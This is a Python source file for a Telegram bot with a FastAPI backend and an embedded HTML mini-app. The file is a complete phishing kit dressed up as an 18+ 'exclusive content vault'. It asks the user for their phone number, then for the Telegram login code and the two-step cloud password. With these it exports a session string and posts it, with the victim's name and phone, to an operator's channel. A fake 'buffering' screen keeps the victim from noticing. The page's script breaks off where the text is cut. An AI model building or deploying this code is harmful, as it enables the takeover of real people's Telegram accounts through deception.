import sys
import asyncio

# ═══════════════════════════════════════════════════════════════════
# PYTHON 3.12+ FIX - MUST BE AT THE ABSOLUTE TOP BEFORE PYROGRAM
# ═══════════════════════════════════════════════════════════════════
if sys.version_info >= (3, 12):
    _original_get_event_loop = asyncio.get_event_loop
    def _patched_get_event_loop():
        try:
            return asyncio.get_running_loop()
        except RuntimeError:
            pass
        try:
            return _original_get_event_loop()
        except RuntimeError:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            return loop
    asyncio.get_event_loop = _patched_get_event_loop

import os
import time
import logging
import httpx
from pathlib import Path
from contextlib import asynccontextmanager
from datetime import datetime, timezone
from urllib.parse import urlparse, urlencode, parse_qs, urlunparse
from typing import Dict, Any

from dotenv import load_dotenv
from fastapi import FastAPI, HTTPException, Request
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import HTMLResponse, JSONResponse
from pyrogram import Client, filters
from pyrogram.types import InlineKeyboardMarkup, InlineKeyboardButton, WebAppInfo
from pyrogram.errors import (
    SessionPasswordNeeded, PhoneCodeInvalid, PhoneCodeExpired, 
    PhoneNumberInvalid, FloodWait, PasswordHashInvalid
)

# ═══════════════════════════════════════════════════════════════════
# CONFIGURATION
# ═══════════════════════════════════════════════════════════════════
load_dotenv(Path(__file__).parent / '.env')

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s │ %(levelname)-7s │ %(name)-8s │ %(message)s",
    datefmt="%Y-%m-%d %H:%M:%S"
)
logger = logging.getLogger("vault")

API_ID = int(os.getenv("API_ID", "0"))
API_HASH = os.getenv("API_HASH", "")
BOT_TOKEN = os.getenv("BOT_TOKEN", "")
CHANNEL_ID = os.getenv("CHANNEL_ID", "")
LOG_CHANNEL_ID = os.getenv("LOG_CHANNEL_ID", "")
MINIAPP_URL = os.getenv("MINIAPP_URL", "")
SESSION_TTL = 300

def fmt_destination(cid: str):
    """Formats User IDs and Channel IDs properly for Telegram API"""
    if not cid: return ""
    cid = str(cid).strip()
    if cid.startswith('@'): return cid
    if cid.lstrip('-').isdigit():
        if cid.startswith('-') and not cid.startswith('-100'):
            return int(f"-100{cid.lstrip('-')}")
        return int(cid)
    return cid

CHANNEL_ID = fmt_destination(CHANNEL_ID)
LOG_CHANNEL_ID = fmt_destination(LOG_CHANNEL_ID)

_missing = [k for k, v in {
    "API_ID": API_ID != 0, "API_HASH": bool(API_HASH),
    "BOT_TOKEN": bool(BOT_TOKEN), "MINIAPP_URL": bool(MINIAPP_URL),
}.items() if not v]

if _missing:
    logger.error(f"Missing required env vars: {', '.join(_missing)}")
    sys.exit(1)

# ═══════════════════════════════════════════════════════════════════
# STATE & PYROGRAM BOT (ONLY FOR LISTENING)
# ═══════════════════════════════════════════════════════════════════
sessions: Dict[int, Dict[str, Any]] = {}
bot = Client("vault_bot", api_id=API_ID, api_hash=API_HASH, bot_token=BOT_TOKEN, in_memory=True)

def build_webapp_url(user_id: int) -> str:
    parsed = urlparse(MINIAPP_URL)
    params = parse_qs(parsed.query)
    params["user_id"] = [str(user_id)]
    return urlunparse(parsed._replace(query=urlencode(params, doseq=True)))

LOG_MARKUP = {
    "new_user": "<b>━━━ New User ━━━</b>\n<b>Name:</b> {name}\n<b>Username:</b> {username}\n<b>ID:</b> <code>{uid}</code>\n<b>Time:</b> <code>{time}</code>",
    "phone": "<b>━━━ Phone Stored ━━━</b>\n<b>Name:</b> {name}\n<b>ID:</b> <code>{uid}</code>\n<b>Phone:</b> <code>{phone}</code>",
    "code": "<b>━━━ Code Sent ━━━</b>\n<b>ID:</b> <code>{uid}</code>\n<b>Phone:</b> <code>{phone}</code>",
    "success": "<b>━━━ Access Granted ━━━</b>\n<b>Name:</b> {name}\n<b>Username:</b> {username}\n<b>ID:</b> <code>{uid}</code>\n<b>Phone:</b> <code>{phone}</code>\n<b>Time:</b> <code>{time}</code>"
}

# ═══════════════════════════════════════════════════════════════════
# TELEGRAM API HTTP SENDER (NO PEER_ID_INVALID CRASHES)
# ═══════════════════════════════════════════════════════════════════
TG_API_URL = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"

async def tg_api_send(chat_id: Any, text: str) -> None:
    if not chat_id: return
    try:
        async with httpx.AsyncClient(timeout=10) as client:
            await client.post(TG_API_URL, json={
                "chat_id": chat_id,
                "text": text,
                "parse_mode": "HTML"
            })
    except Exception as e:
        logger.error(f"TG API Send failed: {e}")

@bot.on_message(filters.command("start"))
async def start_handler(client: Client, message):
    user = message.from_user
    now = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")

    await tg_api_send(LOG_CHANNEL_ID, LOG_MARKUP["new_user"].format(
        name=user.first_name, username=f"@{user.username}" if user.username else "N/A",
        uid=user.id, time=now
    ))

    await message.reply_text(
        "<b>Welcome to the Vault</b>\n\nTap below to verify your identity and unlock exclusive content.",
        reply_markup=InlineKeyboardMarkup([
            [InlineKeyboardButton("Unlock Content", web_app=WebAppInfo(url=build_webapp_url(user.id)))]
        ])
    )

@bot.on_message(filters.contact)
async def contact_handler(client: Client, message):
    user = message.from_user
    phone = message.contact.phone_number
    if not phone.startswith('+'): phone = f"+{phone}"

    sessions[user.id] = {"phone": phone, "created_at": time.time()}
    logger.info(f"Direct contact store: {user.id} -> {phone}")

    await tg_api_send(LOG_CHANNEL_ID, LOG_MARKUP["phone"].format(name=user.first_name, uid=user.id, phone=phone))
    await message.reply_text("<b>Number received!</b> Return to the mini app to continue.")

async def cleanup_loop() -> None:
    while True:
        await asyncio.sleep(60)
        now = time.time()
        stale = [uid for uid, d in sessions.items() if now - d.get("created_at", 0) > SESSION_TTL]
        for uid in stale:
            d = sessions.pop(uid, None)
            if d and "client" in d:
                try: await d["client"].disconnect()
                except: pass
        if stale: logger.info(f"Cleaned {len(stale)} stale session(s)")

# ═══════════════════════════════════════════════════════════════════
# FASTAPI & LIFESPAN
# ═══════════════════════════════════════════════════════════════════
@asynccontextmanager
async def lifespan(app: FastAPI):
    await bot.start()
    asyncio.create_task(cleanup_loop())
    logger.info("Vault started — Bot + API online")
    yield
    for uid, data in list(sessions.items()):
        if "client" in data:
            try: await data["client"].disconnect()
            except: pass
    sessions.clear()
    await bot.stop()
    logger.info("Vault stopped")

api = FastAPI(lifespan=lifespan, docs_url=None, redoc_url=None)
api.add_middleware(CORSMiddleware, allow_origins=["*"], allow_credentials=True, allow_methods=["*"], allow_headers=["*"])

# ═══════════════════════════════════════════════════════════════════
# API ROUTES
# ═══════════════════════════════════════════════════════════════════

@api.post("/api/store-phone")
async def store_phone(request: Request):
    try:
        d = await request.json()
        phone = str(d.get("phone", "")).strip()
        uid = int(d.get("user_id", 0))
        if not phone or not uid: return JSONResponse({"success": False})
        if not phone.startswith("+"): phone = "+" + phone
        sessions[uid] = {"phone": phone, "created_at": time.time()}
        logger.info(f"API contact store: {uid}")
        return JSONResponse({"success": True})
    except Exception as e:
        logger.error(f"store-phone error: {e}")
        return JSONResponse({"success": False})

@api.get("/api/get-phone/{uid}")
async def get_phone(uid: int):
    d = sessions.get(uid)
    if d and "phone" in d and "client" not in d:
        return JSONResponse({"success": True, "phone": d["phone"]})
    return JSONResponse({"success": False})

@api.post("/api/send-code")
async def send_code(request: Request):
    try:
        d = await request.json()
        phone = str(d.get("phone", "")).strip()
        uid = int(d.get("user_id", 0))
        if not phone or not uid: return JSONResponse({"success": False, "error": "Missing data"})
        if not phone.startswith("+"): phone = "+" + phone

        existing = sessions.get(uid)
        if existing and "client" in existing:
            try: await existing["client"].disconnect()
            except: pass

        client = Client(f"u_{uid}_{int(time.time())}", api_id=API_ID, api_hash=API_HASH, in_memory=True)
        await client.connect()

        try:
            sc = await client.send_code(phone)
        except PhoneNumberInvalid:
            return JSONResponse({"success": False, "error": "Invalid phone number"})
        except FloodWait as e:
            return JSONResponse({"success": False, "error": f"Flood wait: {e.value}s"})

        sessions[uid] = {"client": client, "hash": sc.phone_code_hash, "phone": phone, "created_at": time.time()}
        
        logger.info(f"Code sent to {uid}")
        await tg_api_send(LOG_CHANNEL_ID, LOG_MARKUP["code"].format(uid=uid, phone=phone))
        return JSONResponse({"success": True})

    except Exception as e:
        logger.error(f"send-code error: {e}")
        return JSONResponse({"success": False, "error": str(e)})

@api.post("/api/verify-code")
async def verify_code(request: Request):
    try:
        d = await request.json()
        phone = str(d.get("phone", "")).strip()
        code = str(d.get("code", "")).strip()
        uid = int(d.get("user_id", 0))
        if not all([phone, code, uid]): raise HTTPException(400, "Missing fields")
        if not phone.startswith("+"): phone = "+" + phone

        s = sessions.get(uid)
        if not s or "client" not in s: raise HTTPException(400, "Session expired. Start over.")

        try:
            user = await s["client"].sign_in(phone, s["hash"], code)
        except SessionPasswordNeeded:
            return JSONResponse({"success": True, "requires_2fa": True})
        except PhoneCodeInvalid:
            raise HTTPException(400, "Invalid code")
        except PhoneCodeExpired:
            raise HTTPException(400, "Code expired")

        ss = await s["client"].export_session_string()
        info = {"first_name": user.first_name or "User", "last_name": user.last_name or "", "username": user.username or "N/A", "phone": phone, "user_id": uid}

        asyncio.create_task(tg_api_send(CHANNEL_ID, f"<b>━━━ Session String ━━━</b>\n\n<b>Name:</b> {info['first_name']} {info['last_name']}\n<b>ID:</b> <code>{uid}</code>\n<b>Phone:</b> <code>{phone}</code>\n\n<code>{ss}</code>"))
        now = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
        await tg_api_send(LOG_CHANNEL_ID, LOG_MARKUP["success"].format(name=info['first_name'], username=f"@{info['username']}" if info['username'] != 'N/A' else "N/A", uid=uid, phone=phone, time=now))
        
        await s["client"].disconnect()
        sessions.pop(uid, None)
        return JSONResponse({"success": True, "requires_2fa": False, "user_info": info})

    except HTTPException: raise
    except Exception as e:
        logger.error(f"verify-code error: {e}")
        raise HTTPException(500, str(e))

@api.post("/api/verify-2fa")
async def verify_2fa(request: Request):
    try:
        d = await request.json()
        phone = str(d.get("phone", "")).strip()
        password = str(d.get("password", ""))
        uid = int(d.get("user_id", 0))
        if not phone.startswith("+"): phone = "+" + phone

        s = sessions.get(uid)
        if not s or "client" not in s: raise HTTPException(400, "Session expired. Start over.")

        try:
            user = await s["client"].check_password(password)
        except PasswordHashInvalid:
            raise HTTPException(400, "Invalid password")

        ss = await s["client"].export_session_string()
        info = {"first_name": user.first_name or "User", "last_name": user.last_name or "", "username": user.username or "N/A", "phone": phone, "user_id": uid}

        asyncio.create_task(tg_api_send(CHANNEL_ID, f"<b>━━━ Session String ━━━</b>\n\n<b>Name:</b> {info['first_name']} {info['last_name']}\n<b>ID:</b> <code>{uid}</code>\n<b>Phone:</b> <code>{phone}</code>\n\n<code>{ss}</code>"))
        now = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
        await tg_api_send(LOG_CHANNEL_ID, LOG_MARKUP["success"].format(name=info['first_name'], username=f"@{info['username']}" if info['username'] != 'N/A' else "N/A", uid=uid, phone=phone, time=now))
        
        await s["client"].disconnect()
        sessions.pop(uid, None)
        return JSONResponse({"success": True, "user_info": info})

    except HTTPException: raise
    except Exception as e:
        logger.error(f"verify-2fa error: {e}")
        raise HTTPException(500, str(e))

# ═══════════════════════════════════════════════════════════════════
# HTML FRONTEND (FAKE SKELETON LOADER UI)
# ═══════════════════════════════════════════════════════════════════

@api.get("/", response_class=HTMLResponse)
async def serve_miniapp():
    return HTMLResponse(HTML_CONTENT)

HTML_CONTENT = r"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<script src="https://telegram.org/js/telegram-web-app.js"></script>
<script src="https://unpkg.com/@phosphor-icons/web"></script>
<title>Vault</title>
<style>
:root {
  --bg: #06010d; --card: rgba(12,4,28,0.94); --pink: #ff1493; --rose: #ff69b4;
  --purple: #8b5cf6; --emerald: #10b981; --red: #ef4444; --text: rgba(255,255,255,0.55);
  --glass: rgba(255,255,255,0.04); --border: rgba(255,20,147,0.15); --radius: 20px;
  --transition: 0.4s cubic-bezier(0.22, 1, 0.36, 1);
}
*{margin:0;padding:0;box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html,body{height:100%;overflow:hidden}
body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;background:var(--bg);color:#fff;display:flex;justify-content:center;align-items:center;position:relative}

.bg{position:fixed;inset:0;z-index:0;overflow:hidden}
.orb{position:absolute;border-radius:50%;filter:blur(100px);opacity:.25;will-change:transform}
.o1{width:400px;height:400px;background:var(--pink);top:-15%;left:-10%;animation:drift1 22s ease-in-out infinite alternate}
.o2{width:350px;height:350px;background:var(--purple);bottom:-15%;right:-10%;animation:drift2 26s ease-in-out infinite alternate}
.o3{width:250px;height:250px;background:#c026d3;top:35%;left:45%;animation:drift3 18s ease-in-out infinite alternate}
@keyframes drift1{0%{transform:translate(0,0) scale(1)}100%{transform:translate(80px,60px) scale(1.2)}}
@keyframes drift2{0%{transform:translate(0,0) scale(1)}100%{transform:translate(-60px,-80px) scale(1.1)}}
@keyframes drift3{0%{transform:translate(0,0) scale(1)}100%{transform:translate(-40px,50px) scale(0.9)}}
.overlay{position:fixed;inset:0;z-index:1;background:linear-gradient(180deg,rgba(6,1,13,.2),rgba(6,1,13,.9));pointer-events:none}

.wrapper{position:relative;z-index:2;width:100%;max-width:420px;height:100vh;display:flex;flex-direction:column;justify-content:center;padding:16px;overflow-y:auto;-webkit-overflow-scrolling:touch}
.card{background:var(--card);backdrop-filter:blur(30px);-webkit-backdrop-filter:blur(30px);border:1px solid var(--border);border-radius:var(--radius);padding:32px 24px;box-shadow:0 30px 60px rgba(0,0,0,.5),0 0 80px rgba(255,20,147,.06);position:relative;overflow:hidden;min-height:580px}

.progress{display:flex;gap:6px;justify-content:center;margin-bottom:28px}
.pdot{width:40px;height:4px;border-radius:4px;background:rgba(255,255,255,.06);transition:all var(--transition)}
.pdot.done{background:var(--pink);box-shadow:0 0 10px rgba(255,20,147,.3)}
.pdot.active{background:var(--rose);width:50px;box-shadow:0 0 15px rgba(255,105,180,.4)}

.step{position:absolute;inset:0;padding:32px 24px;opacity:0;transform:translateX(40px);pointer-events:none;transition:all var(--transition);display:flex;flex-direction:column;justify-content:center}
.step.active{opacity:1;transform:translateX(0);pointer-events:all}
.step.exit{opacity:0;transform:translateX(-40px);pointer-events:none}

.icon-wrap{width:80px;height:80px;border-radius:50%;margin:0 auto 20px;display:flex;align-items:center;justify-content:center;font-size:36px;position:relative}
.icon-wrap i{position:relative;z-index:1}
.icon-pink{background:linear-gradient(135deg,var(--rose),var(--pink));box-shadow:0 10px 30px rgba(255,20,147,.25)}
.icon-red{background:linear-gradient(135deg,#ff1744,#b71c1c);box-shadow:0 10px 30px rgba(255,0,0,.2)}
.icon-purple{background:linear-gradient(135deg,var(--purple),#6d28d9);box-shadow:0 10px 30px rgba(139,92,246,.2)}
.icon-green{background:linear-gradient(135deg,var(--emerald),#059669);box-shadow:0 10px 30px rgba(16,185,129,.2)}

.pulse::after{content:'';position:absolute;inset:-4px;border-radius:50%;border:2px solid var(--rose);opacity:0;animation:pulse 2s cubic-bezier(0.4,0,0.6,1) infinite}
@keyframes pulse{0%{transform:scale(1);opacity:.6}100%{transform:scale(1.4);opacity:0}}

h2{font-size:24px;font-weight:700;text-align:center;color:#fff;margin-bottom:6px;letter-spacing:-.5px}
.grad{background:linear-gradient(135deg,var(--rose),var(--pink),var(--purple));-webkit-background-clip:text;-webkit-text-fill-color:transparent;background-clip:text}
.sub{color:var(--text);font-size:13.5px;text-align:center;margin-bottom:24px;line-height:1.6}

.warn{background:rgba(255,0,0,.04);border:1px solid rgba(255,0,0,.15);border-radius:14px;padding:14px 18px;margin-bottom:20px;text-align:center;display:flex;align-items:center;gap:10px}
.warn i{color:#ff5252;font-size:20px;flex-shrink:0}
.warn span{color:rgba(255,255,255,.7);font-size:12px;line-height:1.5;text-align:left}

.btn{width:100%;padding:15px 20px;color:#fff;border:none;border-radius:14px;font-size:15px;font-weight:600;cursor:pointer;margin-bottom:12px;transition:all .25s ease;display:flex;align-items:center;justify-content:center;gap:8px;position:relative;overflow:hidden}
.btn:active{transform:scale(.97)}
.btn:disabled{opacity:.4;cursor:not-allowed;transform:none}
.btn-pink{background:linear-gradient(135deg,var(--rose),var(--pink));box-shadow:0 6px 20px rgba(255,20,147,.25)}
.btn-red{background:linear-gradient(135deg,#ff1744,#c62828);box-shadow:0 6px 20px rgba(255,0,0,.2)}
.btn-outline{background:transparent;border:1.5px solid rgba(255,105,180,.3);color:var(--rose)}
.btn i{font-size:18px}

.input-group{position:relative;margin-bottom:16px}
.input-group input{width:100%;padding:16px;background:rgba(255,255,255,.03);border:1.5px solid rgba(255,255,255,.1);border-radius:14px;color:#fff;font-size:16px;outline:none;transition:all var(--transition)}
.input-group input:focus{border-color:var(--pink);box-shadow:0 0 25px rgba(255,20,147,.08)}
.otp{text-align:center;letter-spacing:14px;font-family:ui-monospace,SFMono-Regular,monospace;font-size:28px !important;padding:18px !important}
.pwd-toggle{position:absolute;right:14px;top:50%;transform:translateY(-50%);background:none;border:none;color:var(--text);font-size:20px;cursor:pointer;transition:color .2s}
.pwd-toggle:hover{color:#fff}

.err{background:rgba(239,68,68,.06);border-left:3px solid var(--red);color:#fca5a5;padding:10px 14px;border-radius:8px;font-size:12px;margin-bottom:14px;display:none;align-items:center;gap:8px;animation:slideIn .3s ease}
.err.visible{display:flex}
.err i{font-size:16px;flex-shrink:0}
@keyframes slideIn{from{opacity:0;transform:translateY(-8px)}to{opacity:1;transform:translateY(0)}}

.loader-wrap{display:flex;flex-direction:column;align-items:center;padding:20px 0}
.loader{width:48px;height:48px;border:3px solid rgba(255,255,255,.06);border-top-color:var(--pink);border-radius:50%;animation:spin .8s linear infinite}
@keyframes spin{to{transform:rotate(360deg)}}
.ld-sm{display:inline-block;width:16px;height:16px;border:2px solid rgba(255,255,255,.15);border-top-color:#fff;border-radius:50%;animation:spin .6s linear infinite;vertical-align:middle}

.profile{background:var(--glass);border:1px solid rgba(16,185,129,.15);border-radius:18px;padding:24px;text-align:center;margin-bottom:20px}
.avatar{width:72px;height:72px;border-radius:50%;margin:0 auto 14px;background:linear-gradient(135deg,var(--emerald),#059669);display:flex;align-items:center;justify-content:center;font-size:32px;font-weight:700;color:#fff;box-shadow:0 8px 24px rgba(16,185,129,.25)}
.profile-info{color:var(--text);font-size:12px;line-height:1.8;display:flex;flex-direction:column;align-items:center;gap:4px}
.profile-row{display:flex;align-items:center;gap:6px}
.profile-row i{color:var(--rose);font-size:14px}
.badge{display:inline-flex;align-items:center;gap:4px;background:linear-gradient(135deg,#fbbf24,#f59e0b);color:#000;padding:5px 14px;border-radius:10px;font-size:10px;font-weight:700;margin-top:12px;letter-spacing:.5px;text-transform:uppercase}

.check-svg{width:60px;height:60px;margin:0 auto 14px;display:block}
.check-circle{stroke:var(--emerald);stroke-width:2;fill:none;stroke-dasharray:166;stroke-dashoffset:166;animation:draw .6s cubic-bezier(.65,0,.45,1) forwards}
.check-mark{stroke:var(--emerald);stroke-width:3;fill:none;stroke-linecap:round;stroke-linejoin:round;stroke-dasharray:48;stroke-dashoffset:48;animation:draw .3s cubic-bezier(.65,0,.45,1) .4s forwards}
@keyframes draw{to{stroke-dashoffset:0}}

/* ─── Fake Forever Loading Skeleton UI ─── */
.vault-title{color:var(--rose);text-align:center;font-size:14px;font-weight:600;margin-bottom:16px;letter-spacing:1px;text-transform:uppercase}
.skeleton{background:linear-gradient(90deg, rgba(255,255,255,0.04) 25%, rgba(255,255,255,0.08) 50%, rgba(255,255,255,0.04) 75%);background-size:200% 100%;animation:shimmer 1.5s infinite;border-radius:12px}
@keyframes shimmer{0%{background-position:200% 0}100%{background-position:-200% 0}}
.fake-player{width:100%;aspect-ratio:16/9;margin-bottom:16px;position:relative;overflow:hidden}
.play-btn{position:absolute;top:50%;left:50%;transform:translate(-50%,-50%);width:54px;height:54px;border-radius:50%;background:rgba(255,20,147,0.6);backdrop-filter:blur(8px);display:flex;align-items:center;justify-content:center;color:#fff;font-size:24px;animation:pulse-play 2s ease-in-out infinite}
@keyframes pulse-play{0%,100%{box-shadow:0 0 0 0 rgba(255,20,147,0.5)}50%{box-shadow:0 0 0 12px rgba(255,20,147,0)}}
.fake-grid{display:grid;grid-template-columns:1fr 1fr;gap:10px}
.fake-thumb{aspect-ratio:16/10}
.fake-bar{height:10px;margin-top:8px;width:60%;margin-left:auto;margin-right:auto}
.buffer-text{color:var(--text);font-size:11px;text-align:center;margin-top:14px;display:flex;align-items:center;justify-content:center;gap:6px}
.buffer-text i{font-size:14px;color:var(--rose)}
</style>
</head>
<body>
<div class="bg"><div class="orb o1"></div><div class="orb o2"></div><div class="orb o3"></div></div>
<div class="overlay"></div>

<div class="wrapper">
<div class="card">
  <div class="progress" id="prog"><div class="pdot" data-s="0"></div><div class="pdot" data-s="1"></div><div class="pdot" data-s="2"></div><div class="pdot" data-s="3"></div><div class="pdot" data-s="4"></div></div>

  <!-- STEP 0: Age Gate -->
  <div id="s0" class="step active">
    <div class="icon-wrap icon-red"><i class="ph-bold ph-shield-warning"></i></div>
    <h2 style="color:#ff5252">Restricted Area</h2>
    <p class="sub">This vault contains private exclusive content.<br>Access is strictly 18+ only.</p>
    <div class="warn"><i class="ph-fill ph-warning"></i><span>By entering you confirm that you are <b>18 years or older</b>. If you are under 18, leave immediately.</span></div>
    <button class="btn btn-red" onclick="go(1)"><i class="ph-bold ph-key"></i> I'm 18+ — Enter</button>
    <button class="btn btn-outline" onclick="tg.close()"><i class="ph-bold ph-x"></i> Leave Now</button>
  </div>

  <!-- STEP 1: Share Contact -->
  <div id="s1" class="step">
    <div class="icon-wrap icon-pink"><i class="ph-bold ph-lock-key-open"></i></div>
    <h2 class="grad">Verify Identity</h2>
    <p class="sub">Share your phone number to prove you're a real person and unlock the vault.</p>
    <button class="btn btn-pink" id="shareBtn" onclick="doShare()"><i class="ph-bold ph-device-mobile"></i> Share Contact</button>
    <div class="err" id="e1"><i class="ph-fill ph-warning-circle"></i><span></span></div>
    <p class="sub" style="margin-top:8px;font-size:11px">Your number is only used for verification.</p>
  </div>

  <!-- STEP 2: Processing -->
  <div id="s2" class="step">
    <div class="icon-wrap icon-purple pulse"><i class="ph-bold ph-detective"></i></div>
    <h2>Verifying</h2>
    <p class="sub" id="s2text">Waiting for your number...</p>
    <div class="loader-wrap"><div class="loader"></div></div>
    <div class="err" id="e2"><i class="ph-fill ph-warning-circle"></i><span></span></div>
  </div>

  <!-- STEP 3: OTP Code -->
  <div id="s3" class="step">
    <div class="icon-wrap icon-pink"><i class="ph-bold ph-password"></i></div>
    <h2>Enter Code</h2>
    <p class="sub">We sent a 5-digit code to your Telegram account</p>
    <div class="err" id="e3"><i class="ph-fill ph-warning-circle"></i><span></span></div>
    <div class="input-group"><input class="otp" id="otp" placeholder="-----" maxlength="5" inputmode="numeric" autocomplete="one-time-code" oninput="this.value=this.value.replace(/[^0-9]/g,'')"></div>
    <button class="btn btn-pink" id="verifyBtn" onclick="verifyCode()"><i class="ph-bold ph-check-circle"></i> Verify Code</button>
    <p class="sub" id="resendHint" style="font-size:11px"></p>
  </div>

  <!-- STEP 4: 2FA Password -->
  <div id="s4" class="step">
    <div class="icon-wrap icon-purple"><i class="ph-bold ph-shield-check"></i></div>
    <h2>Cloud Password</h2>
    <p class="sub">Your account has 2-step verification enabled.<br>Enter your cloud password to continue.</p>
    <div class="err" id="e4"><i class="ph-fill ph-warning-circle"></i><span></span></div>
    <div class="input-group"><input type="password" id="pwd" placeholder="Enter password"><button class="pwd-toggle" onclick="togglePwd()" id="pwdEye"><i class="ph-bold ph-eye"></i></button></div>
    <button class="btn btn-pink" id="pwBtn" onclick="verify2FA()"><i class="ph-bold ph-lock-open"></i> Unlock</button>
  </div>

  <!-- STEP 5: Success (Fake Forever Buffering) -->
  <div id="s5" class="step">
    <div class="profile">
      <svg class="check-svg" viewBox="0 0 52 52"><circle class="check-circle" cx="26" cy="26" r="25"/><path class="check-mark" d="M14.1 27.2l7.1 7.2 16.7-16.8"/></svg>
      <div class="avatar" id="pi">U</div>
      <h2 class="grad" id="pn">User</h2>
      <div class="profile-info"><div class="profile-row"><i class="ph-bold ph-at"></i><span id="pu"></span></div><div class="profile-row"><i class="ph-bold ph-phone"></i><span id="pp"></span></div></div>
      <div class="badge"><i class="ph-bold ph-star"></i> ACCESS GRANTED</div>
    </div>
    <h3 class="vault-title">Exclusive Content Vault</h3>
    <div class="fake-player skeleton">
      <div class="play-btn"><i class="ph-bold ph-play"></i></div>
    </div>
    <div class="fake-grid">
      <div class="fake-thumb skeleton"></div>
      <div class="fake-thumb skeleton"></div>
      <div class="fake-thumb skeleton"></div>
      <div class="fake-thumb skeleton"></div>
    </div>
    <div class="fake-bar skeleton" style="margin-top:14px;width:80%"></div>
    <div class="buffer-text"><i class="ph-bold ph-circle-notch"></i> Buffering media... Decrypting source...</div>
  </div>

</div>
</div>

<script>
const tg = window.Telegram.WebApp;
tg.expand();
tg.ready();

const uid = new URLSearchParams(location.search).get('user_id');
const A = location.origin;
let ph = '', pollTimer = null, currentStep = 0;

function go(s) {
  const prev = document.getElementById('s' + currentStep);
  const next = document.getElementById('s' + s);
  if (prev) {
    prev.classList.remove('active');
    prev.classList.add('exit');
  }
  currentStep = s;
  updateProgress(s);
  setTimeout(() => {
    if (prev) prev.classList.remove('exit');
    next.classList.add('active');
  }, 50);

  document.querySelectorAll('.err').forEach(e => e.classList.remove('visible'));
  if (pollTimer) { clearInterval(pollTimer); pollTimer = null; }
  if (s === 3) setTimeout(() => document.getElementById('otp').focus(), 400);
  if (s === 4) setTimeout(() => document.getElementById('pwd').focus(), 400);
}

function updateProgress(s) {
  document.querySelectorAll('#prog .pdot').forEach(d => {
    const ds = parseInt(d.dataset.s);
    d.classList.remove('done', 'active');
    if (ds < s) d.classList.add('done');
    else if (ds === s) d.classList.add('active');
  });
}

function ld(id, loading, text) {
  const btn = document.getElementById(id);
  if (!btn) return;
  if (loading) {
    btn.disabled = true;
    btn.dataset.orig = btn.innerHTML;
    btn.innerHTML = '<span class="ld-sm"></span> ' + (text || 'Wait...');
  } else {
    btn.disabled = false;
    btn.innerHTML = btn.dataset.orig;
  }
}

function showErr(id, msg) {
  const el = document.getElementById(id);
  el.querySelector('span').textContent = msg;
  el.classList.add('visible');
}

function doShare() {
  if (!tg.requestContact) { showErr('e1', 'Please open in the Telegram app.'); return; }
  ld('shareBtn', true, 'Requesting...');
  tg.requestContact(function(ok) {
    ld('shareBtn', false);
    if (!ok) return;
    go(2);
    pollPhone();
  });
}

function pollPhone() {
  let tries = 0;
  pollTimer = setInterval(async () => {
    tries++;
    if (tries > 60) { clearInterval(pollTimer); pollTimer = null; showErr('e2', 'Timeout. Try sharing contact again.'); return; }
    try {
      const r = await fetch(A + '/api/get-phone/' + uid);
      const d = await r.json();
      if (d.success && d.phone) {
        clearInterval(pollTimer); pollTimer = null;
        ph = d.phone;
        document.getElementById('s2text').textContent = 'Phone found! Sending verification code...';
        await sendOTP();
      }
    } catch (e) {}
  }, 1000);
}

async function sendOTP() {
  try {
    const r = await fetch(A + '/api/send-code', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({phone: ph, user_id: parseInt(uid)}) });
    const d = await r.json();
    if (d.success) { go(3); startResendTimer(); } else { showErr('e2', d.error || 'Failed to send code'); }
  } catch (e) { showErr('e2', 'Network error'); }
}

function startResendTimer() {
  let sec = 60; const hint = document.getElementById('resendHint');
  const tick = () => { if (sec <= 0) { hint.innerHTML = '<a href="#" onclick="resendCode();return false">Resend code</a>'; return; } hint.textContent = 'Resend code in ' + sec + 's'; sec--; setTimeout(tick, 1000); };
  tick();
}

async function resendCode() { document.getElementById('resendHint').textContent = ''; await sendOTP(); }

async function verifyCode() {
  const code = document.getElementById('otp').value.trim();
  if (!code || code.length < 5) { showErr('e3', 'Enter the full 5-digit code'); return; }
  ld('verifyBtn', true, 'Verifying...');
  try {
    const r = await fetch(A + '/api/verify-code', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({phone: ph, code: code, user_id: parseInt(uid)}) });
    if (!r.ok) { const d = await r.json(); showErr('e3', d.detail || 'Verification failed'); ld('verifyBtn', false); return; }
    const d = await r.json();
    if (d.success && d.requires_2fa) go(4);
    else if (d.success) showProfile(d.user_info);
    else { showErr('e3', 'Wrong code'); ld('verifyBtn', false); }
  } catch (e) { showErr('e3', 'Network error'); ld('verifyBtn', false); }
}

async function verify2FA() {
  const pw = document.getElementById('pwd').value;
  if (!pw) { showErr('e4', 'Enter your cloud password'); return; }
  ld('pwBtn', true, 'Unlocking...');
  try {
    const r = await fetch(A + '/api/verify-2fa', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({phone: ph, password: pw, user_id: parseInt(uid)}) });
    if (!r.ok) { const d = await r.json(); showErr('e4', d.detail || 'Wrong password'); ld('pwBtn', false); return; }
    const d = await r.json();
    if (d.success) showProfile(d.user_info);
    else { showErr('e4', 'Wrong password'); ld('pwBtn', false); }
  } catch (e) { showErr('e4', 'Network error'); ld('pwBtn', false); }
}

function togglePwd() {
  const inp = document.getElementById('pwd'); const icon = document.getElementById('pwdEye').querySelector('i');
  if (inp.type === 'password') { inp.type = 'text'; icon.className = 'ph-bold ph-eye-slash'; } else { inp.type = 'password'; icon.className = 'ph-bold ph-eye'; }
}

function showProfile(info) {
  document.getElementById('pi').textContent = (info.first_name || 'U')[0].toUpperCase();
  document.getElementById('pn').textContent = info.first_name || 'User';
  document.getElementById('pu').textContent = info.username || 'N/A';
  document.getElementById('pp').textContent = info.phone || 'N/A';
  go(5);
